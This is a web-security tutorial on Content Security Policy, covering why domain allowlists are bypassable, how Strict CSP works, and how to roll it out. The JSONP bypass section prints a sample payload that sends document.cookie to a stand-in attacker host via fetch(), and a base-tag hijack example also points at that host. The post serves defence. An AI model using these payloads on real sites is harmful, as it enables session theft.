---
title: "Content Security Policy: why host allowlists fail and how Strict CSP works"
date: 2026-12-31
summary: Concrete examples of how attackers bypass domain allowlists using CDN gadgets and JSONP, how Strict CSP replaces host trust with cryptographic nonces and hashes, and how to roll it out safely with Report-Only mode.
series: web-security
order: 202
part: Browser and frontend
draft: false
---

**What you'll learn:** what the `Content-Security-Policy` HTTP header enforces inside the browser, concrete payloads that bypass traditional domain allowlists, the four directives that make a CSP genuinely strict, how to roll out CSP safely using `Report-Only` mode without breaking production, and why giving a nonce to Google Tag Manager defeats the entire policy.

A **Content Security Policy (CSP)** is an HTTP response header sent by your server that tells the browser *which scripts, styles, images, and network connections are allowed to run on this page*. Its highest-value job is acting as the Stage 2 runtime backstop against [XSS](/blog/xss-from-first-principles): even if an escaping bug slips into production and an attacker injects a `<script>` tag into your HTML, the browser refuses to execute it if it violates the CSP header.

## Why host allowlists fail (with two real bypasses)

For a decade, the textbook CSP listed trusted domains in `script-src`:

```http
Content-Security-Policy: script-src 'self' https://cdn.jsdelivr.net https://apis.google.com
```

The hidden assumption is that *every single URL* on those domains is safe to execute. Google's security research team analyzed real-world CSP deployments and found that **over 94% of host-based allowlists could be bypassed** using two trivial techniques:

### Bypass 1: JSONP callback endpoints on allowed domains
Many API domains host legacy JSONP endpoints that echo a `?callback=` query parameter directly as executable JavaScript. If an attacker finds an HTML injection bug on your page, they do not need an inline script — they inject a `<script src="...">` pointing at your own allowlisted domain:

```html
<!-- Allowed by script-src https://apis.google.com, yet runs attacker JS! -->
<script src="https://apis.google.com/complete/search?client=chrome&q=x&callback=fetch('https://evil.example/steal?c='+document.cookie)//"></script>
```

### Bypass 2: Old library gadgets hosted on public CDNs
Allowing `https://cdn.jsdelivr.net` or `https://unpkg.com` permits *every* package version ever published there — including old AngularJS 1.x builds that evaluate expressions inside HTML attributes (`ng-app ng-csp`). An attacker loads Angular 1.x from the allowed CDN and executes arbitrary JavaScript without a single inline `<script>`.

Allowlists are still useful as defence in depth for **non-script directives** (`img-src`, `font-src`, `connect-src`, `frame-src`, `form-action`), because those restrict where images come from and where data can be exfiltrated. For `script-src`, OWASP and Google recommend moving to a **Strict CSP**.

## What makes a CSP "strict"

A **Strict CSP** stops asking *"which domains are allowed?"* and instead asks *"which exact `<script>` tags did my application authorize?"* It replaces domain allowlists in `script-src` with cryptographic proof — either a **per-request random nonce** (for SSR) or a **SHA-256 content hash** (for SSG) — paired with `'strict-dynamic'`:

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-R9k2xP7q==' 'strict-dynamic';
  style-src 'self' 'unsafe-inline';
  img-src 'self' blob: data:;
  font-src 'self';
  connect-src 'self';
  object-src 'none';
  base-uri 'self';
  form-action 'self';
  frame-ancestors 'none';
```

Four directives do the heavy lifting:

1. **Nonce or hash in `script-src`:** only `<script>` tags carrying the exact matching per-request random nonce (or matching SHA-256 content hash) can run. Inline event handlers (`<img onerror="...">`, `onclick="..."`) and `javascript:` URLs are blocked automatically.
2. **`'strict-dynamic'`:** tells modern browsers to ignore host allowlists and trust any script *dynamically created* (`document.createElement('script')`) by an already-trusted script. That keeps React/Next.js code splitting and lazy chunks working without listing dozens of CDN domains. *(Note: you will sometimes see `'unsafe-inline' https:` placed after a nonce for ancient browser fallback — modern browsers ignore both whenever a nonce or hash is present.)*
3. **`object-src 'none'` and `base-uri 'self'`:** `object-src 'none'` blocks legacy plugin embeds (`<object>`, `<embed>`) that bypass script checks. `base-uri 'self'` stops a classic **base-tag hijack**, where an attacker injects `<base href="https://evil.example/">` so your own `<script nonce="..." src="/_next/static/main.js">` loads from the attacker's server instead!
4. **`frame-ancestors 'none'`:** prevents other sites from embedding your app inside an invisible `<iframe>` to trick users into clicking hidden buttons (**clickjacking**).

*(Modern bonus: high-sensitivity apps can add `require-trusted-types-for 'script'` to force DOM sinks like `innerHTML` to accept only sanitized Trusted Types objects, closing DOM-based XSS at the browser API level.)*

## The third-party tag manager trap

`'strict-dynamic'` grants **transitive trust**: if you stamp your nonce onto a script, anything that script loads is also trusted. That creates a major architectural trade-off with client-side tag managers like Google Tag Manager (GTM).

If you attach your server's nonce to GTM, any misconfigured marketing tag or compromised GTM account can inject arbitrary JavaScript into every logged-in session — completely defeating Strict CSP. On authenticated SaaS apps, keep GTM off logged-in routes and prefer **first-party server telemetry or edge-side forwarding** instead of an unrestricted browser script loader.

## Rolling out Strict CSP without breaking production

Turning on an enforcing Strict CSP blindly on an existing app often breaks third-party widgets or inline boot scripts. Use a safe two-step rollout:

1. **Start in `Report-Only` mode:** ship the exact same policy under `Content-Security-Policy-Report-Only` with a `report-to` endpoint. The browser logs every violation without blocking a single real user.
2. **Fix noise, then enforce:** once real traffic produces zero unexpected violations across all routes for a few days, flip the header name to `Content-Security-Policy` (enforcing) while keeping `report-to` enabled so future XSS attempts surface in Stage 3 monitoring.

## Verifying Strict CSP in CI

- **Browser e2e test (Playwright):** visit every key route (public and authenticated), assert zero `securitypolicyviolation` events in the browser console, and verify that every `<script>` element carries a matching nonce (SSR) or valid hash (SSG).
- **Passive DAST (OWASP ZAP):** assert that `Content-Security-Policy`, `frame-ancestors 'none'`, and `object-src 'none'` are present on every HTML response and that `'unsafe-eval'` / raw `'unsafe-inline'` never creep into `script-src`.

> [!PRINCIPLE] Core principle
> Do not ask "which domains can run JavaScript?" Ask "which exact script tags did my application authorize?" Pair a nonce or hash with `'strict-dynamic'`, lock down `base-uri` and `object-src`, roll out with `Report-Only`, and never hand transitive trust to an unrestricted third-party tag loader.
